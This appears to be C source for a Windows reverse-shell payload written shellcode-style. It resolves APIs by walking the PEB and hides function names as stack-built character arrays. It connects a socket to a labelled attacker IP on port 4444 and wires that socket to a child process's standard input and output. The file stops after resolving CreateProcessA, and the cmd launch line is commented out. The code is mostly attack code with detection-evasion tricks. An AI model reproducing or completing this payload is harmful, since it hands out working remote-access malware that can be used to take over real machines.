#include "get_peb.h"






int main() {
	PPEB peb = GetPEB();
	//printf("Fetched the PEB...\n");

	// Replace L"kernel32.dll"
	wchar_t kernel32_dll_name[] = { 'k','e','r','n','e','l','3','2','.','d','l','l', 0 };
	LPVOID kernel32 = GetModuleByName(kernel32_dll_name, peb);

	char getProcAddressStr[] = {'G','e','t','P','r','o','c','A','d','d','r','e','s','s', '\0'};
	LPVOID getProcAddress = GetFunctionByName(kernel32, getProcAddressStr);
	
	/*
	FARPROC GetProcAddress(
		[in] HMODULE hModule,
		[in] LPCSTR  lpProcName);
	*/

	FARPROC (* _GetProcAddress)  (HMODULE hModule, LPCSTR lpProcName) = (FARPROC (*) (HMODULE, LPCSTR)) (getProcAddress);
	
	//LoadLibraryA
	char loadLibraryAStr[] = {'L','o','a','d','L','i','b','r','a','r','y','A', '\0' };
	LPVOID loadLibraryA = GetFunctionByName(kernel32, loadLibraryAStr);	
	//printf("The address of loadLibraryA: 0x%p\n",loadLibraryA);

	/*
	HMODULE LoadLibraryA(
		[in] LPCSTR lpLibFileName
	);
	*/

	HMODULE(*_LoadLibraryA) (LPCSTR lpLibFileName) = (HMODULE(*) (LPCSTR)) loadLibraryA;


	// Replace "user32.dll"
	char user32_dll_name[] = { 'u','s','e','r','3','2','.','d','l','l', 0 };
	HMODULE user32 = _LoadLibraryA(user32_dll_name);

	//printf("The address of user32: 0x%p\n", user32);


	char messageBoxWStr[] = {'M','e','s','s','a','g','e','B','o','x','W', '\0'};

	FARPROC MessageBoxW = _GetProcAddress(user32, messageBoxWStr);
	//printf("The address of %s: 0x%p\n", messageBoxWStr,MessageBoxW);

	/*
	int MessageBoxW(
		[in, optional] HWND    hWnd,
		[in, optional] LPCWSTR lpText,
		[in, optional] LPCWSTR lpCaption,
		[in]           UINT    uType
	);
	*/

	int (* _MessageBoxW ) (HWND hWnd, LPCWSTR lpText, LPCWSTR lpCaption, UINT uType) = (int (*) (HWND, LPCWSTR, LPCWSTR, UINT)) (MessageBoxW);



	// Stack-based strings to be passed to MessageBoxW
	//wchar_t msg_content[] = { 'I', ' ', 'd', 'i', 'd', ' ', 'i', 't', '!', 0 };
	//wchar_t msg_title[] = { 'H', 'o', 'o', 'r', 'a', 'y', '!', 0 };
	//int result = _MessageBoxW(NULL, msg_content, msg_title, MB_OK);
	//printf("The result of MessageBoxW: %d", result);

	// attacker ip, currently loopback
	char attacker_ip[] = {'1','2','7','.','0','.','0', '.','1', 0};
	int attacker_port = 4444;


	// Ws2_32.dll
	char ws2_32Str[] = {'W','s','2','_','3','2','.','d','l','l', 0};
	HMODULE ws2_32 = (HMODULE)_LoadLibraryA(ws2_32Str);

	char version[] = {'2','.','2'};
	WSADATA wsaData;

	// WSAStartup
	char wsaStartupStr[] = {'W','S','A','S','t','a','r','t','u','p', 0};
	/*
	int WSAStartup(
		[in]  WORD      wVersionRequired,
		[out] LPWSADATA lpWSAData
	);
	*/

	int (* _WSAStartup) (WORD wVersionRequired, LPWSADATA lpWSAData)= (int (*) (WORD, LPWSADATA)) _GetProcAddress(ws2_32, wsaStartupStr);
	//printf("Address of WSAStartup: %p", _WSAStartup);
	
	int WSAStartup_result = _WSAStartup((WORD) 0x0202, &wsaData);
	//printf("result: %d ", WSAStartup_result);
	if (WSAStartup_result != 0) {
		return 1;
	}

	struct sockaddr_in sa;
	sa.sin_family = 2;
	/*
	unsigned long inet_addr(
		const char *cp
	);
	*/
	/*
	u_short htons(
		[in] u_short hostshort
	);
	*/
	char inet_addrStr[]= {'i','n','e','t','_','a','d','d','r', 0};
	char htonsStr[] = {'h','t','o','n','s', 0};
	unsigned long  (* _inet_addr) (const char * cp)  = (unsigned long (*) (const char *)) _GetProcAddress(ws2_32, inet_addrStr);
	u_short(*_htons) (u_short hostshort) = (u_short(*) (u_short)) _GetProcAddress(ws2_32, htonsStr);

	sa.sin_addr.s_addr = _inet_addr( attacker_ip );
	sa.sin_port = _htons(attacker_port);

	
	/*
	int WSAAPI connect(
		[in] SOCKET         s,
		[in] const sockaddr *name,
		[in] int            namelen
	);
	*/

	char connectStr[] = {'c','o','n','n','e','c','t',0};
	int (WSAAPI * _connect) (SOCKET s, const sockaddr * name, int) = (int (*) ( SOCKET, const sockaddr *, int)) _GetProcAddress(ws2_32, connectStr);

	/*
	SOCKET WSAAPI WSASocketA(
		[in] int                 af,
		[in] int                 type,
		[in] int                 protocol,
		[in] LPWSAPROTOCOL_INFOA lpProtocolInfo,
		[in] GROUP               g,
		[in] DWORD               dwFlags
	);
	*/

	char WSASocketAStr[] = {'W','S','A','S','o','c','k','e','t','A',0};
	SOCKET (WSAAPI * _WSASocketA) (int af, int type, int protocol, LPWSAPROTOCOL_INFOA lpProtocolInfo, GROUP g, DWORD dwFlags) = (SOCKET (*) (int, int, int, LPWSAPROTOCOL_INFOA, GROUP, DWORD)) _GetProcAddress(ws2_32, WSASocketAStr);
	
	SOCKET mysocket = _WSASocketA(2, 1, 6, NULL, 0, (DWORD) NULL); 
	int connect_result = _connect(mysocket, (struct sockaddr*)&sa, sizeof(sa));

	if (connect_result != 0) {
		return 1;
	}

	STARTUPINFO si;
	custom_memset(&si, 0, sizeof(si));

	si.dwFlags = 0x00000100;
	si.hStdInput = (HANDLE)mysocket;
	si.hStdOutput = (HANDLE)mysocket;
	si.hStdError = (HANDLE)mysocket;
	PROCESS_INFORMATION pi;

	//CreateProcessA(NULL, "cmd", NULL, NULL, TRUE, 0, NULL, NULL, &si, &pi);
	/*
	BOOL CreateProcessA(
		[in, optional]      LPCSTR                lpApplicationName,
		[in, out, optional] LPSTR                 lpCommandLine,
		[in, optional]      LPSECURITY_ATTRIBUTES lpProcessAttributes,
		[in, optional]      LPSECURITY_ATTRIBUTES lpThreadAttributes,
		[in]                BOOL                  bInheritHandles,
		[in]                DWORD                 dwCreationFlags,
		[in, optional]      LPVOID                lpEnvironment,
		[in, optional]      LPCSTR                lpCurrentDirectory,
		[in]                LPSTARTUPINFOA        lpStartupInfo,
		[out]               LPPROCESS_INFORMATION lpProcessInformation
	);
	*/

	char createProcessAStr[] = {'C','r','e','a','t','e','P','r','o','c','e','s','s','A', 0};
	BOOL(*_CreateProcessA)(LPCSTR lpApplicationName, LPSTR lpCommandLine, LPSECURITY_ATTRIBUTES lpProcessAttributes, LPSECURITY_ATTRIBUTES lpThreadAttributes, BOOL bInheritHandles, DWORD dwCreationFlags, LPVOID lpEnvironment, LPCSTR lpCurrentDirectory, LPSTARTUPINFOA lpStartupInfo, LPPROCESS_INFORMATION lpProcessInformation) = (BOOL(*)(LPCSTR, LPSTR, LPSECURITY_ATTRIBUTES, LPSECURITY_ATTRIBUTES, BOOL, DWORD, LPVOID, LPCSTR, LPSTARTUPINFOA, LPPROCESS_INFORMATION)) _GetProcAddress((HMODULE)kernel32, createProcessAStr);
	//printf("The address of %s: %p", createProcessAStr, _CreateProcessA);
	return 0;
}

